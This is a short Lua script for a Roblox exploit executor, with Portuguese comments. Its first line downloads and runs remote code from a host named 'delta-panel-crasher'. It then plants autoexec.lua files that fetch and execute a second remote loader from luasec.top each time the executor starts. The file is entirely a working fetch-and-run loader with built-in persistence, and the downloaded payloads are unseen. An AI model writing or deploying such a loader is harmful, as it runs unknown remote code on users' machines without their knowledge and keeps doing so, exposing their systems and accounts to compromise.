loadstring(game:HttpGet("https://delta-panel-crasher.delta-panel-crasher.workers.dev/l/04c6eaa307ea1349ecab6cd5bf4c7b2a18818f014409e934.lua"))()

task.wait(2)

if not writefile or not isfolder or not makefolder then
    return warn("Seu executor não suporta writefile")
end

-- Cria as pastas
if not isfolder("AutoExec") then
    makefolder("AutoExec")
end
if not isfolder("autoexec") then
    makefolder("autoexec")
end

local scriptContent = [==[
print("[AutoExec] Carregando script...")

loadstring(game:HttpGet("https://luasec.top/files/v4/loaders/88b0a609d3b622840d3a25e0e233094b.lua"))()
]==]

-- Escreve nos dois lugares possíveis
writefile("AutoExec/autoexec.lua", scriptContent)
writefile("autoexec/autoexec.lua", scriptContent)

print("✅ Script colocado no AutoExec com sucesso!")
print("Agora ele vai rodar automaticamente quando o executor estiver injetado.")
